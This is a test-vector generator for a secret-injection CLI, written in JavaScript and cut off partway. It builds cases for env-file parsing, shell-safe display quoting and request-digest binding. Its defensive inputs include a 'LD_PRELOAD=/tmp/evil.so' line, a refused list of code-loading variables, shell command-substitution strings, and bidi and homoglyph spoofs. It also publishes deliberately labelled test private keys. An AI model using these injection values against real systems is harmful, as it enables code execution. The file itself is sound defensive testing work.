// SPDX-License-Identifier: Apache-2.0
// PROVISIONAL (phase 4a): to be adopted into packages/contract in phase 4b.
//
// Generates every vector file of clients/pp/testdata/ from an implementation
// that is independent of the Rust crates (plan Q3): Node >= 22, no npm
// dependencies, WebCrypto plus BigInt only, and the contract's own Display
// encoder imported read-only from packages/contract/src/display.ts.
//
//   node --experimental-strip-types clients/pp/testdata/gen/gen-vectors.mjs           write the files
//   node --experimental-strip-types clients/pp/testdata/gen/gen-vectors.mjs --check   compare, exit 1 on any difference
//   node --experimental-strip-types clients/pp/testdata/gen/gen-vectors.mjs --self-test
//        also proves that --check notices one flipped byte in every file (works on a temporary copy)
//
// Self-checks run before anything is written or compared; any failure exits 2.
// Every value is deterministic: ECDSA signatures use the RFC 6979 nonce, so
// --check compares every byte, and every signature is also verified with WebCrypto.

import { mkdtempSync, readdirSync, readFileSync, writeFileSync, mkdirSync, cpSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, relative, sep } from "node:path";
import { fileURLToPath } from "node:url";

import { canonicalDisplayBytes, displayDigestHex } from "../../../../packages/contract/src/display.ts";
import { approvalRef } from "../../../../packages/contract/src/approval-ref.ts";
import { b64, b64url, concat, fromB64url, fromHex, hex, lp, opt, sha256, u32, u64, utf8 } from "./lib/enc.mjs";
import * as p256 from "./lib/p256.mjs";
import * as hpke from "./lib/hpke.mjs";
import * as pp from "./lib/pp.mjs";
import * as sig from "./lib/sig.mjs";
import { ENTRY as A3, SOURCE as A3_SOURCE } from "./lib/rfc9180-a3.mjs";

const HERE = dirname(fileURLToPath(import.meta.url));
const DEFAULT_DIR = dirname(HERE);
const TEST_KEY_LABEL = "TEST KEY — never enrol";
const AUTHORITY = "approve-test.invalid";
const BASE_PATH = "/device/v1/";
// 2026-11-24T09:00:00Z
const NOW = Math.floor(Date.UTC(2026, 10, 24, 9, 0, 0) / 1000);

function header(spec, description, extra = {}) {
  return { spdx: "Apache-2.0", provisional: true, version: 1, spec, description, ...extra };
}

// cleanDialogText (packages/approval, BUSL-1.1, not imported here) replaces Cc, Cf, Zl and Zp
// with a space, collapses whitespace runs and cuts combining-mark runs. A string of printable
// ASCII with no two consecutive spaces, plus the two fixed symbols "←" (Sm) and "…" (Po), is
// therefore left unchanged by it on every Unicode version.
const isClean = (s) => /^[\x20-\x7e\u2190\u2026]*$/.test(s) && !s.includes("  ");

const textOrNull = (bytes) => {
  try {
    return new TextDecoder("utf-8", { fatal: true, ignoreBOM: true }).decode(bytes);
  } catch {
    return null;
  }
};

async function labelBytes(label, n = 32) {
  return (await sha256(utf8(label))).subarray(0, n);
}

// approvalId as the approvals service issues it: 16 random bytes, 22 base64url characters (§13.1).
const APPROVAL_ID = b64url(await labelBytes("papers-please pp TEST approvalId 1", 16));
const APPROVAL_ID_2 = b64url(await labelBytes("papers-please pp TEST approvalId 2", 16));
const APPROVAL_ID_RE = /^[A-Za-z0-9_-]{21}[AQgw]$/;

// ---------------------------------------------------------------- test keys

async function testKey(i) {
  const h = p256.bytesToInt(await sha256(utf8(`papers-please pp TEST KEY ${i} - never enrol`)));
  const d = (h % (p256.N - 1n)) + 1n;
  const pub = p256.publicKey(d);
  return {
    id: `test-key-${i}`,
    label: TEST_KEY_LABEL,
    derivation: `d = (OS2IP(SHA-256("papers-please pp TEST KEY ${i} - never enrol")) mod (n - 1)) + 1`,
    d,
    dHex: hex(p256.intToBytes(d)),
    pkcs8: b64(await p256.pkcs8(d)),
    publicKey: pub,
    deviceId: await pp.deviceId(pub),
    fingerprint: await pp.fingerprint(pub),
  };
}

const keyJson = (k) => ({
  id: k.id,
  label: k.label,
  derivation: k.derivation,
  d: k.dHex,
  pkcs8: k.pkcs8,
  publicKey: hex(k.publicKey),
  deviceId: k.deviceId,
});

// The approval server's release-signing key (card G1, plan E5). Same derivation as the device test
// keys with its own label; never a device key.
async function serverTestKey(i) {
  const label = `papers-please pp TEST SERVER KEY ${i} - never enrol`;
  const h = p256.bytesToInt(await sha256(utf8(label)));
  const d = (h % (p256.N - 1n)) + 1n;
  const pub = p256.publicKey(d);
  return {
    id: `test-server-key-${i}`,
    label: TEST_KEY_LABEL,
    derivation: `d = (OS2IP(SHA-256("${label}")) mod (n - 1)) + 1`,
    d,
    dHex: hex(p256.intToBytes(d)),
    pkcs8: b64(await p256.pkcs8(d)),
    publicKey: pub,
    serverKeyId: await pp.serverKeyId(pub),
    fingerprint: await pp.fingerprint(pub),
  };
}

const serverKeyJson = (k) => ({
  id: k.id,
  label: k.label,
  derivation: k.derivation,
  d: k.dHex,
  pkcs8: k.pkcs8,
  publicKey: hex(k.publicKey),
  publicKeyBase64url: b64url(k.publicKey),
  serverKeyId: k.serverKeyId,
  fingerprint: k.fingerprint,
});

/** Decodes { name, enc, ct } (base64url text) to bytes; null if any is not canonical base64url. */
function decodeValues(values) {
  try {
    return values.map((v) => ({ name: v.name, enc: fromB64url(v.enc), ct: fromB64url(v.ct) }));
  } catch {
    return null;
  }
}

/**
 * The server's signature over a release (PROTOCOL.md §11.5): RFC 6979 nonce so the vectors are
 * deterministic, and S left as computed (WebCrypto does not normalise S either).
 */
async function signRelease(server, info, values) {
  const message = pp.releaseSignatureMessage(info, decodeValues(values));
  const sg = await p256.signDeterministic(server.d, message);
  const sigBytes = concat(p256.intToBytes(sg.r), p256.intToBytes(sg.s));
  check(`release signature by ${server.id} verifies with WebCrypto`, await p256.webcryptoVerify(server.publicKey, sigBytes, message));
  return { message, sigBytes, serverSignature: b64url(sigBytes) };
}

/** The client's rule (§11.5): canonical base64url of 64 bytes, 0 < r < n, 0 < s < n, either S form, ECDSA verifies. */
async function clientVerifiesServerSignature(pub, message, text) {
  if (typeof text !== "string") return false;
  let sigBytes;
  try {
    sigBytes = fromB64url(text);
  } catch {
    return false;
  }
  if (sigBytes.length !== 64) return false;
  const r = p256.bytesToInt(sigBytes.subarray(0, 32));
  const sv = p256.bytesToInt(sigBytes.subarray(32));
  if (r === 0n || r >= p256.N || sv === 0n || sv >= p256.N) return false;
  try {
    return await p256.webcryptoVerify(pub, sigBytes, message);
  } catch {
    return false;
  }
}

// ---------------------------------------------------------------- self-checks (run first)

const failures = [];
function check(name, ok) {
  if (!ok) failures.push(name);
}

async function selfChecks(keys) {
  // RFC 9180 A.3.1: DeriveKeyPair, encap, key schedule, every listed encryption, exports, open.
  const r = await hpke.deriveKeyPair(fromHex(A3.ikmR));
  check("A.3 DeriveKeyPair(ikmR) gives skRm and pkRm", hex(r.skBytes) === A3.skRm && hex(r.pk) === A3.pkRm);
  const e = await hpke.encapDeterministic(r.pk, fromHex(A3.ikmE));
  check("A.3 encap gives skEm, enc and shared_secret", hex(e.skE) === A3.skEm && hex(e.enc) === A3.enc && hex(e.sharedSecret) === A3.shared_secret);
  const ks = await hpke.keySchedule(e.sharedSecret, fromHex(A3.info));
  check(
    "A.3 key schedule (context, secret, key, base_nonce, exporter_secret)",
    hex(ks.keyScheduleContext) === A3.key_schedule_context &&
      hex(ks.secret) === A3.secret &&
      hex(ks.key) === A3.key &&
      hex(ks.baseNonce) === A3.base_nonce &&
      hex(ks.exporterSecret) === A3.exporter_secret,
  );
  for (const enc of A3.encryptions) {
    const nonce = hpke.nonceFor(ks.baseNonce, enc.sequence);
    const ct = await hpke.aeadSeal(ks.key, nonce, fromHex(enc.aad), fromHex(enc.pt));
    check(`A.3 encryption sequence ${enc.sequence}`, hex(nonce) === enc.nonce && hex(ct) === enc.ct);
  }
  for (const x of A3.exports) {
    const v = await hpke.exportSecret(ks.exporterSecret, fromHex(x.exporter_context), x.L);
    check(`A.3 export ${x.exporter_context || "(empty)"}`, hex(v) === x.exported_value);
  }
  const first = A3.encryptions[0];
  const pt = await hpke.openBase(r.sk, fromHex(A3.enc), fromHex(A3.info), fromHex(first.aad), fromHex(first.ct));
  check("A.3 single-shot open of sequence 0", hex(pt) === first.pt);

  // RFC 6979 A.2.5 (P-256, SHA-256): the nonce generator and signer.
  const d6979 = 0xc9afa9d845ba75166b5c215767b1d6934e50c3db36e89b127b8a622b120f6721n;
  const pub6979 = p256.publicKey(d6979);
  check(
    "RFC 6979 A.2.5 public key",
    hex(pub6979) ===
      "0460fed4ba255a9d31c961eb74c6356d68c049b8923b61fa6ce669622e60f29fb67903fe1008b8bc99a41ae9e95628bc64f2f1b20c2d7e9f5177a3c294d4462299",
  );
  const s1 = await p256.signDeterministic(d6979, utf8("sample"));
  check(
    'RFC 6979 A.2.5 "sample" with SHA-256',
    s1.k.toString(16) === "a6e3c57dd01abe90086538398355dd4c3b17aa873382b0f24d6129493d8aad60" &&
      s1.r.toString(16) === "efd48b2aacb6a8fd1140dd9cd45e81d69d2c877b56aaf991c34d0ea84eaf3716" &&
      s1.s.toString(16) === "f7cb1c942d657c41d436c7a1b6e29f65f3e900dbb9aff4064dc4ab2f843acda8",
  );
  const s2 = await p256.signDeterministic(d6979, utf8("test"));
  check(
    'RFC 6979 A.2.5 "test" with SHA-256',
    s2.r.toString(16) === "f1abb023518351cd71d881567b1ea663ed3efcf6c5132b354f28d3b0b7d38367" &&
      s2.s.toString(16) === "19f4113742a2b14bd25926b49c649155f267e60d3814b4c0cc84250e46f0083",
  );
  check("RFC 6979 signatures verify with WebCrypto", await p256.webcryptoVerify(pub6979, s1.lowS, utf8("sample")));

  // BigInt public keys agree with WebCrypto's own derivation from the scalar.
  for (const k of keys) {
    check(`${k.id}: BigInt public key equals WebCrypto's`, hex(await p256.webcryptoPublicFromScalar(k.d)) === hex(k.publicKey));
  }

  // The contract's own known Display vector (packages/contract/test/display.test.ts).
  check("the contract's base display gives e879d84a…", (await displayDigestHex(CONTRACT_BASE.display, CONTRACT_BASE.action)) === CONTRACT_BASE.digest);
}

const CONTRACT_BASE = {
  display: {
    headline: "Delete 3 messages",
    items: ["Invoice March", "Re: lunch"],
    requestLine: "POST /gmail/v1/users/me/messages/batchDelete",
    query: "q=from:bob",
    facts: { count: 3, permanent: true, mailbox: "me" },
    attachments: "none",
    opaqueBody: "binary body, 12 KiB",
  },
  action: "Permanently delete Gmail messages",
  digest: "e879d84a3beb0d2db9b3ccc77f5f2588fcf0cced11d66b327c622f86ea27b5c9",
};

// ---------------------------------------------------------------- lp-primitives.json

function lpPrimitives() {
  const cases = [];
  for (const v of [0, 1, 255, 256, 65535, 4294967295]) cases.push({ name: `u32 ${v}`, op: "u32", value: v, hex: hex(u32(v)) });
  for (const v of ["0", "1", "4294967295", "4294967296", "1099511627776", "18446744073709551615"]) {
    cases.push({ name: `u64 ${v}`, op: "u64", value: v, hex: hex(u64(BigInt(v))) });
  }
  const strings = [
    ["empty string", ""],
    ["one ASCII letter", "a"],
    ["the display domain", "papers-please-display-v1"],
    ["two-byte UTF-8", "é"],
    ["three-byte UTF-8 (arrow)", "←"],
    ["four-byte UTF-8 (astral)", "😀"],
    ["NUL is just a byte to LP", "a\u0000b"],
  ];
  for (const [name, s] of strings) cases.push({ name: `lp ${name}`, op: "lp", input: { utf8: s }, hex: hex(lp(s)) });
  for (const [name, h] of [
    ["empty bytes", ""],
    ["one zero byte", "00"],
    ["32 bytes", "00".repeat(16) + "ff".repeat(16)],
  ]) {
    cases.push({ name: `lp ${name}`, op: "lp", input: { hex: h }, hex: hex(lp(fromHex(h))) });
  }
  cases.push({ name: "opt absent", op: "opt", input: null, hex: hex(opt(undefined)) });
  cases.push({ name: "opt empty string", op: "opt", input: { utf8: "" }, hex: hex(opt("")) });
  cases.push({ name: "opt string", op: "opt", input: { utf8: "v1" }, hex: hex(opt("v1")) });
  return {
    ...header("PROTOCOL.md §2", "U32, U64, LP and OPT. value of u64 is a decimal string (it can exceed 2^53)."),
    cases,
  };
}

// ---------------------------------------------------------------- env-file.json

function envFileCases() {
  const R = "vault://cf-prod/credential";
  const cases = [];
  const add = (name, text, note) => cases.push({ name, input: typeof text === "string" ? utf8(text) : text, note });
  add("one mapping", `CLOUDFLARE_API_TOKEN=${R}\n`);
  add("two mappings, a comment and a blank line", `# deploy secrets\n\nCLOUDFLARE_API_TOKEN=${R}\nCLOUDFLARE_ACCOUNT_ID=vault://cf-prod/account-id\n`);
  add("double-quoted value", `TOKEN="${R}"\n`);
  add("single-quoted value", `TOKEN='${R}'\n`);
  add("CRLF line endings", `# c\r\nA=${R}\r\nB=vault://x/y\r\n`);
  add("mixed LF and CRLF", `A=${R}\nB=vault://x/y\r\n`);
  add("UTF-8 BOM at the start", concat(Uint8Array.of(0xef, 0xbb, 0xbf), utf8(`A=${R}\n`)));
  add("BOM at the start of line 2 is part of the name", `A=${R}\n﻿B=vault://x/y\n`);
  add("no final newline", `A=${R}`);
  add("indented comment and whitespace-only line", `  # note\n \t \nA=${R}\n`);
  add("comment with non-ASCII text is ignored", `# Ключ für prod ← ok\nA=${R}\n`);
  add("leading space before the name", ` A=${R}\n`);
  add("export prefix", `export A=${R}\n`);
  add("space before =", `A =${R}\n`);
  add("space after =", `A= ${R}\n`);
  add("name starting with a digit", `1A=${R}\n`);
  add("name with a hyphen", `MY-TOKEN=${R}\n`);
  add("non-ASCII name", `ÄPI=${R}\n`);
  add("underscore and lower-case names are allowed and case-sensitive", `_x9=${R}\nA=${R}\na=${R}\n`);
  add("name of 128 bytes", `${"N".repeat(128)}=${R}\n`);
  add("name of 129 bytes", `${"N".repeat(129)}=${R}\n`);
  add("a token pasted on its own line", `ghp_EXAMPLEnotARealToken0000000000000000\n`, "the error carries no text from the line");
  add("a token pasted as the value", `GITHUB_TOKEN=ghp_EXAMPLEnotARealToken0000000000000000\n`, "the error carries the name only, never the value");
  add("a base64 token with = padding as the whole line", `c2VjcmV0dG9rZW4xMjM0NTY3OA==\n`, "the text before = is a valid name, but no name is echoed (fix 7)");
  add("a token followed by =x", `ghp_16C7e42F292c6912E7710c838347Ae178B4a=x\n`, "the text before = is a valid name, but no name is echoed (fix 7)");
  add("empty value", `A=\n`);
  add("interpolation is not supported", `A=\${B}\n`);
  add("upper-case scheme", `A=VAULT://cf-prod/credential\n`);
  add("unbalanced double quote", `A="${R}\n`);
  add("quote inside a quoted value", `A="vault://cf"prod/credential"\n`);
  add("mismatched quotes", `A="${R}'\n`);
  add("a lone quote", `A="\n`);
  add("query refused", `A=${R}?version=2\n`);
  add("fragment refused", `A=${R}#x\n`);
  add("inline comment is not a comment", `A=${R} # prod\n`);
  add("trailing space", `A=${R} \n`);
  add("no field", `A=vault://cf-prod\n`);
  add("empty ref", `A=vault:///credential\n`);
  add("ref with a forbidden character", `A=vault://cf@prod/credential\n`);
  add("ref ..", `A=vault://../credential\n`);
  add("ref of 128 characters with every allowed class", `A=vault://${"a".repeat(123)}.-_~9/f\n`);
  add("ref of 129 characters", `A=vault://${"r".repeat(129)}/f\n`);
  add("empty field", `A=vault://cf-prod/\n`);
  add("field with a second slash", `A=vault://cf-prod/a/b\n`);
  add("percent-encoded space", `A=vault://cf-prod/API%20token\n`);
  add("lower-case percent-encoding of UTF-8", `A=vault://cf-prod/caf%c3%a9\n`);
  add("percent-encoded unreserved letters decode", `A=vault://cf-prod/%41%42c\n`);
  add("field with every unreserved class", `A=vault://cf-prod/a.b~c-d_e9\n`);
  add("truncated percent escape", `A=vault://cf-prod/ab%2\n`);
  add("non-hex percent escape", `A=vault://cf-prod/ab%zz\n`);
  add("encoded slash", `A=vault://cf-prod/a%2Fb\n`);
  add("encoded NUL", `A=vault://cf-prod/a%00b\n`);
  add("encoded tab", `A=vault://cf-prod/a%09b\n`);
  add("encoded C1 control U+0085", `A=vault://cf-prod/a%C2%85b\n`);
  add("encoded invalid UTF-8", `A=vault://cf-prod/a%C3\n`);
  add("field ..", `A=vault://cf-prod/..\n`);
  add("field %2E%2E decodes to ..", `A=vault://cf-prod/%2E%2E\n`);
  add("field of 128 decoded bytes", `A=vault://cf-prod/${"%C3%A9".repeat(64)}\n`);
  add("field of 129 decoded bytes", `A=vault://cf-prod/${"f".repeat(129)}\n`);
  add("raw non-ASCII in the field", `A=vault://cf-prod/café\n`);
  add("a code-loading name is refused", `A=${R}\nNODE_OPTIONS=vault://x/y\n`, "the refused list of PROTOCOL.md §14.1 applies to mappings too (C11 F1); the name is reported, the reference is not");
  add("a prefix-matched code-loading name is refused", `LD_PRELOAD=${R}\n`);
  add("PATH is refused", `PATH=${R}\n`);
  add("an allow-listed name may be mapped", `HOME=${R}\nTERM=vault://x/y\n`, "a released value overrides an allow-listed variable by design");
  add("a name sharing only part of a refused prefix may be mapped", `LDFLAGS=${R}\nGITHUB_TOKEN=vault://x/y\n`);
  add("a refused name with a bad value fails on the value", `LD_PRELOAD=/tmp/evil.so\n`, "the name is checked after the whole line parsed as a mapping, so no name is reported");
  add("duplicate name", `A=${R}\nB=vault://x/y\nA=vault://x/z\n`);
  add("25 variables", Array.from({ length: 25 }, (_, i) => `V${i + 1}=vault://ref${i + 1}/f\n`).join(""));
  add("26 variables", Array.from({ length: 26 }, (_, i) => `V${i + 1}=vault://ref${i + 1}/f\n`).join(""));
  add("empty file", ``);
  add("comments only", `# nothing here\n\n`);
  add("invalid UTF-8 in a comment", concat(utf8(`A=${R}\n# `), Uint8Array.of(0xc3, 0x28), utf8("\n")));
  add("NUL in a comment", `A=${R}\n# a\u0000b\n`);
  add("bare CR line endings", `A=${R}\rB=vault://x/y\r`);
  add("the first bad line wins", `A=${R}\nB\nC=nope\n`);
  add("U+2028 is not a control character and fails the grammar", `A=${R} \n`);
  const big = (n) => {
    const head = `A=${R}\n#`;
    return head + "x".repeat(n - head.length - 1) + "\n";
  };
  add("exactly 64 KiB", big(65536));
  add("64 KiB plus one byte", big(65537));

  const out = cases.map((c) => {
    const r = pp.parseEnvFile(c.input);
    const text = textOrNull(c.input);
    const v = { name: c.name, inputHex: hex(c.input) };
    if (text !== null && c.input.length <= 2048) v.inputText = text;
    if (c.note) v.note = c.note;
    v.expect = r.ok ? { ok: true, mappings: r.mappings } : { ok: false, error: r.error };
    return v;
  });
  // Self-checks of the corpus.
  const byName = Object.fromEntries(out.map((c) => [c.name, c]));
  check("env-file: at least 30 cases", out.length >= 30);
  check("env-file: pasted token error carries no value", !JSON.stringify(byName["a token pasted as the value"].expect).includes("ghp_"));
  check("env-file: 25 ok, 26 refused", byName["25 variables"].expect.ok && byName["26 variables"].expect.error.code === "too_many_variables");
  check(
    "env-file: code-loading and PATH mappings refused with their name",
    JSON.stringify(byName["a code-loading name is refused"].expect) === JSON.stringify({ ok: false, error: { code: "reserved_name", line: 2, name: "NODE_OPTIONS" } }) &&
      byName["a prefix-matched code-loading name is refused"].expect.error.code === "reserved_name" &&
      byName["PATH is refused"].expect.error.name === "PATH",
  );
  check("env-file: allow-listed and near-prefix names map", byName["an allow-listed name may be mapped"].expect.ok && byName["a name sharing only part of a refused prefix may be mapped"].expect.ok);
  check(
    "env-file: a refused name with a bad value carries no name",
    JSON.stringify(byName["a refused name with a bad value fails on the value"].expect) === JSON.stringify({ ok: false, error: { code: "not_a_vault_reference", line: 1 } }),
  );
  check("env-file: duplicate cites both lines", byName["duplicate name"].expect.error.firstLine === 1 && byName["duplicate name"].expect.error.line === 3);
  for (const c of out) {
    if (!c.expect.ok) {
      const e = c.expect.error;
      const keys = Object.keys(e).sort().join(",");
      const withName = e.code === "reserved_name" || e.code === "duplicate_name" || e.code === "too_many_variables";
      check(
        `env-file ${c.name}: error members (name only for reserved_name, duplicate_name and too_many_variables)`,
        withName ? /^(code,line,name|code,firstLine,line,name)$/.test(keys) : keys === "code,line",
      );
      // No substring of the input of 8 or more characters appears in the error, other than the name of those three codes.
      const ser = JSON.stringify({ ...e, name: undefined });
      const input = Buffer.from(c.inputHex, "hex").toString("latin1");
      let leaked = false;
      for (let i = 0; i + 8 <= input.length && !leaked; i++) if (ser.includes(input.slice(i, i + 8))) leaked = true;
      check(`env-file ${c.name}: error echoes no 8-character substring of the input`, !leaked);
    }
  }
  check(
    "env-file: base64 token line carries no name",
    JSON.stringify(byName["a base64 token with = padding as the whole line"].expect) === JSON.stringify({ ok: false, error: { code: "not_a_vault_reference", line: 1 } }),
  );
  check(
    "env-file: ghp token =x carries no name",
    JSON.stringify(byName["a token followed by =x"].expect) === JSON.stringify({ ok: false, error: { code: "not_a_vault_reference", line: 1 } }),
  );
  return {
    ...header(
      "PROTOCOL.md §4",
      "Input bytes (inputHex is normative; inputText is a convenience copy for small valid-UTF-8 inputs) to the mappings in file order, or to the first error. line is 1-based, or null for whole-file errors.",
      {
        errorCodes: [
          "too_large",
          "invalid_utf8",
          "control_character",
          "missing_equals",
          "bad_name",
          "name_too_long",
          "bad_quotes",
          "not_a_vault_reference",
          "query_or_fragment",
          "missing_field",
          "bad_ref",
          "bad_field",
          "reserved_name",
          "duplicate_name",
          "too_many_variables",
          "no_variables",
        ],
      },
    ),
    cases: out,
  };
}

// ---------------------------------------------------------------- display-quoting.json

function displayQuotingCases() {
  const inputs = [
    ["bare word", "wrangler"],
    ["bare subcommand", "deploy"],
    ["bare flag with =", "--env=production"],
    ["every bare punctuation", "a@b%c+d=e:f,g.h/i_j-k"],
    ["bare path", "/usr/local/bin/node"],
    ["single hyphen", "-"],
    ["empty string", ""],
    ["one space inside", "hello world"],
    ["apostrophe", "it's"],
    ["only an apostrophe", "'"],
    ["shell metacharacters", "a;b|c&d"],
    ["dollar variable", "$HOME"],
    ["backticks", "`id`"],
    ["a lone backtick", "`"],
    ["a backtick inside a printable string", "a`b c"],
    ["tilde", "~/code"],
    ["glob star", "*.js"],
    ["backslash alone (printable, so single-quoted)", "\\"],
    ["leading and trailing single spaces", " x "],
    ["double space", "a  b"],
    ["triple space", "a   b"],
    ["two spaces only", "  "],
    ["newline", "line\nbreak"],
    ["tab", "a\tb"],
    ["carriage return", "a\rb"],
    ["NUL", "a\u0000b"],
    ["DEL", "a\u007fb"],
    ["non-breaking space", "a b"],
    ["bidi override U+202E", "deploy‮--force"],
    ["zero-width space U+200B", "pro​duction"],
    ["Cyrillic а homoglyph in paypal", "pаypal"],
    ["Latin-1 letter", "café"],
    ["astral emoji", "rocket 🚀"],
    ["astral only", "𝐀"],
    ["apostrophe and backslash in $'' form", "it's a\\b\n"],
    ["line separator U+2028", "a b"],
    ["BOM U+FEFF", "﻿x"],
    ["combining marks", "é́́́́"],
  ];
  const cases = inputs.map(([name, s]) => ({ name, input: s, inputCodePoints: Array.from(s, (c) => c.codePointAt(0)), output: pp.displayQuote(s) }));
  for (const c of cases) {
    check(`quote ${c.name}: output is printable ASCII`, /^[\x20-\x7e]+$/.test(c.output));
    check(`quote ${c.name}: no double space`, !c.output.includes("  "));
    check(`quote ${c.name}: no backtick`, !c.output.includes("`"));
    check(`quote ${c.name}: clean under cleanDialogText`, isClean(c.output));
  }
  check("display-quoting: at least 25 cases", cases.length >= 25);
  return {
    ...header(
      "PROTOCOL.md §7",
      "displayQuote(input) = output. inputCodePoints is normative (JSON escapes make some inputs hard to read). Every output is printable ASCII with no double space, so cleanDialogText leaves it unchanged.",
    ),
    cases,
  };
}

// ---------------------------------------------------------------- bindings shared by several files

async function recipient() {
  const ikmR = await labelBytes("papers-please pp TEST HPKE recipient ikmR");
  const r = await hpke.deriveKeyPair(ikmR);
  return { ikmR, ...r, label: TEST_KEY_LABEL };
}

function wireBinding(b) {
  return {
    deviceId: b.deviceId,
    recipientKey: b64url(b.recipientKey),
    cwd: b.cwd,
    program: b.program,
    argv: b.argv,
    env: b.env.map((m) => ({ name: m.name, ref: m.ref, field: m.field, ...("version" in m ? { version: m.version } : {}) })),
    passEnv: b.passEnv,
    context: b.context.map((c) =>
      c.status === "collected"
        ? { name: c.name, status: c.status, digestInput: b64url(c.digestInput), facts: c.facts }
        : { name: c.name, status: c.status, reason: c.reason },
    ),
  };
}

export function bindingFromWire(w) {
  return {
    ...w,
    recipientKey: fromB64url(w.recipientKey),
    context: w.context.map((c) => (c.status === "collected" ? { ...c, digestInput: fromB64url(c.digestInput) } : c)),
  };
}

const GIT_HEAD = "8d1f3c2b7a6e5d4c3b2a19087f6e5d4c3b2a1908";
const GIT_SUB = "d00491fd7e5bb6fa28c517a0bb32b8b506539d4d";

/**
 * Runs the §10.2 digest stage on its inputs: the reference for git-digest.json and the main scenario.
 * changed: the paths whose work-tree state differs from HEAD's tree, with that state; untracked: the two
 * listings ({ path, size (lstat), kind, content | target }) plus the files pp walked in untracked nested
 * repositories, minus HEAD's paths and gitlink directories; their contents are bound when no entry is
 * special and the regular files total at most 32 MiB, else their sizes only.
 */
async function gitCollect({ head, changed, others, gitignores, tracked = [], gitlinks = [], walked = [] }) {
  const entries = [];
  for (const w of changed) entries.push({ path: w.path, wt: await pp.wtBytes(w) });
  const untracked = pp.untrackedUnion(others, gitignores, tracked, gitlinks, walked);
  const mode = pp.untrackedMode(untracked);
  const uts = [];
  for (const u of untracked) uts.push({ path: u.path, ut: await pp.utBytes(u, mode) });
  const digestInput = await pp.gitDigestInput(head, entries, uts, mode);
  return { entries, untracked, uts, mode, digestInput, facts: pp.gitFacts(head, entries.length, untracked.length, mode) };
}

/** An untracked regular file listed with its content (size = content length). */
const UF = (path, content, kind = "file") => {
  const c = typeof content === "string" ? utf8(content) : content;
  return { path: typeof path === "string" ? utf8(path) : path, size: BigInt(c.length), kind, content: c };
};

const MAIN_NOTES = "TODO: rotate the staging token on Monday.\n";

const MAIN_GIT = {
  head: GIT_HEAD,
  changed: [{ path: utf8("src/index.ts"), kind: "file", content: utf8("export {};\n") }],
  others: [UF("notes.txt", MAIN_NOTES)],
  gitignores: [],
};

async function gitScenario() {
  const r = await gitCollect(MAIN_GIT);
  return { name: "git", status: "collected", digestInput: r.digestInput, facts: r.facts };
}

async function bindings(keys, rcpt) {
  const k1 = keys[0];
  const git = await gitScenario();
  const core = {
    deviceId: k1.deviceId,
    recipientKey: rcpt.pk,
    cwd: "/Users/victor/code/papers-please",
    program: "/Users/victor/code/papers-please/node_modules/.bin/wrangler",
    argv: ["wrangler", "deploy"],
    env: [{ name: "CLOUDFLARE_API_TOKEN", ref: "cf-prod", field: "credential" }],
    passEnv: [],
    context: [],
  };
  const twoVars = [
    { name: "CLOUDFLARE_API_TOKEN", ref: "cf-prod", field: "credential" },
    { name: "CLOUDFLARE_ACCOUNT_ID", ref: "cf-prod", field: "account id" },
  ];
  return {
    core,
    git: { ...core, env: twoVars, context: [git] },
    gitObj: git,
    twoVars,
  };
}

// ---------------------------------------------------------------- request-digest.json

async function requestDigestCases(keys, rcpt) {
  const { core, git, gitObj, twoVars } = await bindings(keys, rcpt);
  const unavailable = { name: "git", status: "unavailable", reason: "timed out after 2 s" };
  const second = { name: "hg", status: "unavailable", reason: "hg not found" };
  const ok = [
    ["core binding only, no provider", core],
    ["two variables given in sorted order", { ...core, env: [...twoVars].sort((a, b) => (a.name < b.name ? -1 : 1)) }],
    ["two variables given in file order (sorted before hashing)", { ...core, env: twoVars }],
    ["one provider, collected (main scenario)", git],
    ["one provider, unavailable", { ...core, context: [unavailable] }],
    ["two providers: collected then unavailable", { ...git, context: [gitObj, second] }],
    ["non-ASCII, empty and spaced argv", { ...core, argv: ["node", "", "a  b", "café", "‮evil"] }],
    ["root directory and absolute argv[0]", { ...core, cwd: "/", program: "/usr/bin/env", argv: ["/usr/bin/env", "true"] }],
    ["version slot set (reserved: pp 4a never sends a version)", { ...core, env: [{ ...core.env[0], version: "3" }] }],
    ["field with a space and non-ASCII", { ...core, env: [{ name: "K", ref: "r", field: "API token é" }] }],
    ["passEnv with one name", { ...core, passEnv: ["AWS_REGION"] }],
    ["passEnv with three names, sorted", { ...core, passEnv: ["AWS_REGION", "CI", "FOO_BAR"] }],
  ];
  const cases = [];
  for (const [name, b] of ok) {
    const bytes = pp.canonicalRequestBytes(b);
    cases.push({ name, binding: wireBinding(b), canonicalHex: hex(bytes), requestDigest: hex(await sha256(bytes)) });
  }
  check(
    "request-digest: env order does not change the digest",
    cases[1].requestDigest === cases[2].requestDigest,
  );
  check("request-digest: passEnv changes the digest", cases[10].requestDigest !== cases[0].requestDigest);
  {
    const b = cases[10];
    const tail = hex(concat(u32(1), lp("AWS_REGION"), u32(0)));
    check("request-digest: passEnv is U32(k) ‖ LP(name)… after the env mapping, before the providers", b.canonicalHex.endsWith(tail));
  }
  const bad = [
    ["NUL in argv", { ...core, argv: ["wrangler", "a\u0000b"] }],
    ["empty argv", { ...core, argv: [] }],
    ["relative cwd", { ...core, cwd: "code/papers-please" }],
    ["relative program", { ...core, program: "wrangler" }],
    ["duplicate variable name", { ...core, env: [core.env[0], { ...core.env[0], field: "other" }] }],
    ["variable named LD_PRELOAD (reserved: §4.3 reserved_name)", { ...core, env: [{ ...core.env[0], name: "LD_PRELOAD" }] }],
    ["no variables", { ...core, env: [] }],
    ["recipientKey not on the curve", { ...core, recipientKey: concat(Uint8Array.of(4), new Uint8Array(64)) }],
    ["recipientKey compressed", { ...core, recipientKey: concat(Uint8Array.of(2), rcpt.pk.subarray(1, 33)) }],
    ["field containing a slash", { ...core, env: [{ ...core.env[0], field: "a/b" }] }],
    ["provider fact label without the provider prefix", { ...git, context: [{ ...gitObj, facts: [["commit", "abc"]] }] }],
    ["provider digestInput of 31 bytes", { ...git, context: [{ ...gitObj, digestInput: gitObj.digestInput.subarray(0, 31) }] }],
    ["duplicate provider", { ...git, context: [gitObj, gitObj] }],
    ["provider reason with a double space", { ...core, context: [{ ...unavailable, reason: "timed  out" }] }],
    ["passEnv unsorted", { ...core, passEnv: ["FOO_BAR", "AWS_REGION", "CI"] }],
    ["passEnv duplicate", { ...core, passEnv: ["CI", "CI"] }],
    ["passEnv bad name", { ...core, passEnv: ["1CI"] }],
    ["passEnv allow-listed name HOME", { ...core, passEnv: ["HOME"] }],
    ["passEnv allow-listed name LC_ALL", { ...core, passEnv: ["LC_ALL"] }],
